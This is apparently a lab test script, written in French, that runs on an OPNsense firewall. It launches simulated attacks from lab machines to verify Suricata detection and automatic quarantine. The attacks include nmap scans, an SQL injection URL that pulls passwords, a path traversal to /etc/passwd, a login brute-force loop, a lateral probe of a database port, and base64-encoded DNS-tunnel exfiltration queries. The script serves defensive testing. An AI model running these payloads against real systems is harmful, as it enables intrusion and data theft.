#!/bin/sh
# Projet 6 - Zero Trust - P5 : campagne de tests en labo (etat B), lancee SUR OPNsense (root).
#
#   sh campagne_labo_p5.sh [test ...]     defaut : tous, dans l'ordre ci-dessous
#
# Les machines de test sont pilotees en SSH (rssh.py : utilisateur debian-lab, sudo). Chaque attaque
# est lancee en arriere-plan sur la machine (nohup) : une fois la source en quarantaine, le pare-feu
# ne peut plus lui parler (regle 0b), la sortie est donc recuperee apres la levee.
#
# Preuves dans /root/p5-preuves/<test>/ : journal reponse_auto, contenu de l'alias, journal pf,
# alertes eve.json, sortie de la machine attaquante (curl avant / apres quarantaine).
set -u
P=/root/p5-preuves; mkdir -p $P
RA=/usr/local/opnsense/scripts/reponse_auto/reponse_auto.py
J=/var/log/reponse_auto/reponse.json
EVE=/var/log/suricata/eve.json
RSSH=/root/p5/rssh.py
ATT=192.168.100.10; CLI=192.168.100.20; PC2=10.0.21.11; WEB=10.0.10.10; BD=10.0.22.50

log() { echo "== $(date -u +%FT%T) $*" | tee -a $P/campagne.log; }

# lance un script en arriere-plan sur une machine ; sortie dans /root/p5_<test>.txt de la machine
lancer() { # hote test script
    $RSSH "$1" "nohup sh -c '$3' > /root/p5_$2.txt 2>&1 &" >/dev/null 2>&1
}
recuperer() { # hote test
    RT=30 $RSSH "$1" "cat /root/p5_$2.txt" > $P/$2/machine_$1.txt 2>&1
}

debut() { # test
    mkdir -p $P/$1
    L0=$(wc -l < $J); E0=$(wc -l < $EVE)
    log "$1 : debut"
}
fin() { # test ip_a_liberer|-
    sleep ${ATTENTE:-25}
    tail -n +$((L0+1)) $J | grep -v '"battement"' > $P/$1/reponse.json
    tail -n +$((E0+1)) $EVE | grep '"event_type":"alert"' | grep '"signature_id":1000' > $P/$1/alertes.json
    pfctl -t QUARANTAINE -T show > $P/$1/alias_pendant.txt 2>&1
    # le label pf des regles 0a/0b est l'uuid MVC : on le retrouve par la table
    for lbl in $(pfctl -sr | grep '<QUARANTAINE>' | sed -n 's/.*label "\([^"]*\)".*/\1/p'); do
        grep -h "$lbl" /var/log/filter/latest.log | tail -n 20
    done > $P/$1/pf_bloque.log
    if [ "$2" != "-" ]; then
        python3 $RA --liberer "$2" >/dev/null
        sleep 35
        pfctl -t QUARANTAINE -T show > $P/$1/alias_apres_levee.txt 2>&1
    fi
    python3 - "$P/$1/reponse.json" <<'PY' | tee -a $P/campagne.log
import json, sys
for l in open(sys.argv[1]):
    e = json.loads(l)
    if e["evenement"] in ("quarantaine", "notification", "ignore_liste_blanche", "disjoncteur", "echec_api", "levee", "demarrage"):
        print("   ", e["evenement"], e.get("ip"), e.get("sid", ""), "mttr_ms=%s" % e.get("mttr_ms", "-"),
              e.get("action_suricata", ""), e.get("raison", ""), e.get("erreur", "")[:80])
PY
}

# ------------------------------------------------------------------ tests
t_a1_scan() {        # T1 : scan SYN WAN -> 1000001 (drop) -> quarantaine, levee auto 30 min
    debut a1_scan
    lancer $ATT a1_scan "echo avant \$(curl -s -m3 -o /dev/null -w %{http_code} http://$WEB/); date -u +%T.%N; nmap -sS -Pn -n -p 1-300 --max-retries 0 -T4 10.0.23.100 | tail -3; sleep 6; echo apres \$(curl -s -m3 -o /dev/null -w %{http_code} http://$WEB/)"
    fin a1_scan $ATT; recuperer $ATT a1_scan
}
t_a6_sqli() {        # T7 : injection SQL -> 1000008 (drop) -> quarantaine
    debut a6_sqli
    lancer $ATT a6_sqli "echo avant \$(curl -s -m3 -o /dev/null -w %{http_code} http://$WEB/); date -u +%T.%N; echo sqli \$(curl -s -m3 -o /dev/null -w %{http_code} \"http://$WEB/?id=1%20UNION%20SELECT%20password%20FROM%20users\"); sleep 6; echo apres \$(curl -s -m3 -o /dev/null -w %{http_code} http://$WEB/)"
    fin a6_sqli $ATT; recuperer $ATT a6_sqli
}
t_a6_traversee() {   # T8 : traversee de repertoire -> 1000009 (drop) -> quarantaine
    debut a6_traversee
    lancer $ATT a6_traversee "date -u +%T.%N; echo trav \$(curl -s -m3 --path-as-is -o /dev/null -w %{http_code} \"http://$WEB/../../etc/passwd\"); sleep 6; echo apres \$(curl -s -m3 -o /dev/null -w %{http_code} http://$WEB/)"
    fin a6_traversee $ATT; recuperer $ATT a6_traversee
}
t_a6_login() {       # T6 : force brute /login (12 POST) -> 1000007 (alert) -> quarantaine
    debut a6_login
    lancer $ATT a6_login "date -u +%T.%N; for i in \$(seq 1 12); do curl -s -m2 -o /dev/null -w \"%{http_code} \" -d user=admin -d pass=essai\$i http://$WEB/login; done; echo; sleep 6; echo apres \$(curl -s -m3 -o /dev/null -w %{http_code} http://$WEB/)"
    fin a6_login $ATT; recuperer $ATT a6_login
}
t_a5_ssh() {         # T5 : tentatives SSH depuis le WAN (8 SYN /22) -> 1000006 -> quarantaine
    debut a5_ssh
    lancer $ATT a5_ssh "date -u +%T.%N; for i in \$(seq 1 8); do nc -z -w1 10.0.23.100 22; done; sleep 6; echo apres \$(curl -s -m3 -o /dev/null -w %{http_code} http://$WEB/)"
    fin a5_ssh $ATT; recuperer $ATT a5_ssh
}
t_a4_lateral() {     # T9 : PC2 (Employes) -> BD 3306 -> 1000003 -> quarantaine SANS levee auto
    debut a4_lateral
    lancer $PC2 a4_lateral "date -u +%T.%N; nc -z -w2 $BD 3306; echo rc=\$?; sleep 6; echo apres_web \$(curl -s -m3 -o /dev/null -w %{http_code} http://$WEB/)"
    sleep 25
    python3 - <<PY > $P/a4_lateral/etat_avant_levee.txt
import json; e = json.load(open("/var/db/reponse_auto/quarantaines.json")); print(json.dumps(e, indent=1))
PY
    ATTENTE=0 fin a4_lateral $PC2; recuperer $PC2 a4_lateral
}
t_liste_blanche() {  # T13 : le client legitime (liste blanche) fait une injection SQL -> drop, PAS de quarantaine
    debut liste_blanche
    lancer $CLI liste_blanche "date -u +%T.%N; echo sqli \$(curl -s -m3 -o /dev/null -w %{http_code} \"http://$WEB/?q=1%20union%20select%201\"); sleep 4; echo apres \$(curl -s -m3 -o /dev/null -w %{http_code} http://$WEB/)"
    fin liste_blanche -; recuperer $CLI liste_blanche
}
t_redemarrage() {    # R1 : quarantaine active, kill -9 du script -> daemon -r relance, quarantaine reappliquee
    debut redemarrage
    lancer $ATT redemarrage "nmap -sS -Pn -n -p 1-300 --max-retries 0 -T4 10.0.23.100 >/dev/null"
    sleep 20
    pgrep -f reponse_auto.py | head -1 > $P/redemarrage/pid_avant.txt
    pfctl -t QUARANTAINE -T flush 2>&1                  # simule la table videe (redemarrage du pare-feu)
    pkill -9 -f 'python3 .*reponse_auto.py'
    log "   kill -9 du script, table pf videe"
    sleep 12
    pgrep -f reponse_auto.py | head -1 > $P/redemarrage/pid_apres.txt
    fin redemarrage $ATT
}
t_rotation() {       # R2 : rotation d'eve.json (mv + HUP) -> le script suit le nouveau fichier
    debut rotation
    mv $EVE $EVE.p5rot && pkill -HUP -x suricata; sleep 5
    E0=0
    lancer $ATT rotation "curl -s -m3 -o /dev/null \"http://$WEB/?id=1%20UNION%20SELECT%201\""
    fin rotation $ATT
    cat $EVE.p5rot $EVE > /tmp/eve.fusion && mv /tmp/eve.fusion $EVE.p5rot   # on garde l'historique
}
t_panne_api() {      # R3 : interface web (API) arretee -> 3 essais puis echec_api ; retablie -> quarantaine
    debut panne_api
    pkill -x lighttpd; log "   lighttpd arrete"
    lancer $ATT panne_api "curl -s -m3 -o /dev/null \"http://$WEB/?id=1%20UNION%20SELECT%201\"; sleep 30; curl -s -m3 -o /dev/null \"http://$WEB/?id=2%20UNION%20SELECT%202\""
    sleep 15
    nohup configctl webgui restart >/dev/null 2>&1 </dev/null; log "   interface web relancee"
    fin panne_api $ATT
}
t_etats() {          # T2 : connexion deja etablie (avant l'alerte) -> query_states + del_state la coupent (etats_supprimes >= 1)
    debut etats
    B64=$(base64 <<'PY' | tr -d '\n'
import socket, sys, time
s = socket.create_connection((sys.argv[1], 80)); print("connexion ouverte", time.strftime("%T"), flush=True)
try:
    for i in range(30):
        s.sendall(b"GET / HTTP/1.1\r\nHost: w\r\n\r\n"); s.settimeout(2)
        if not s.recv(65536): raise ConnectionError("fermee")
        time.sleep(1)
    print("toujours ouverte")
except Exception as e:
    print("connexion coupee", time.strftime("%T"), type(e).__name__)
PY
)
    RT=20 $RSSH $ATT "echo $B64 | base64 -d > /root/tenir.py" >/dev/null 2>&1
    lancer $ATT etats "python3 /root/tenir.py $WEB & sleep 4; curl -s -m3 -o /dev/null http://$WEB/?id=1%20UNION%20SELECT%201; wait"
    sleep 3; pfctl -ss | grep -c "$ATT" > $P/etats/etats_pf_apres.txt
    fin etats $ATT; recuperer $ATT etats
}
t_dns_tunnel() {     # T10 : tunnel DNS depuis Employes -> 1000018 -> notification seule (pas de quarantaine)
    debut dns_tunnel
    # requetes envoyees directement au resolveur du pare-feu (le resolv.conf des VM du labo pointe ailleurs)
    B64=$(base64 <<'PY' | tr -d '\n'
import random, socket, struct, sys
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1)
for i in range(12):
    nom = "aGVsbG8td29ybGQtZXhmaWx0cmF0aW9uLXRlc3Q%02d.exfil.exemple.net" % i
    q = struct.pack(">HHHHHH", random.randint(0, 65535), 0x0100, 1, 0, 0, 0)
    q += b"".join(bytes([len(p)]) + p.encode() for p in nom.split(".")) + b"\0" + struct.pack(">HH", 1, 1)
    s.sendto(q, (sys.argv[1], 53))
    try: s.recv(512); print(i, "reponse")
    except OSError: print(i, "sans reponse")
PY
)
    RT=20 $RSSH $PC2 "echo $B64 | base64 -d > /root/dns_tunnel.py" >/dev/null 2>&1
    lancer $PC2 dns_tunnel "python3 /root/dns_tunnel.py 10.0.21.1"
    fin dns_tunnel -; recuperer $PC2 dns_tunnel
}

TESTS=${*:-"t_a1_scan t_a6_sqli t_a6_traversee t_a6_login t_a5_ssh t_a4_lateral t_liste_blanche t_etats t_dns_tunnel t_redemarrage t_rotation t_panne_api"}
log "campagne P5 : $TESTS"
for t in $TESTS; do $t; done
log "campagne P5 : fin"
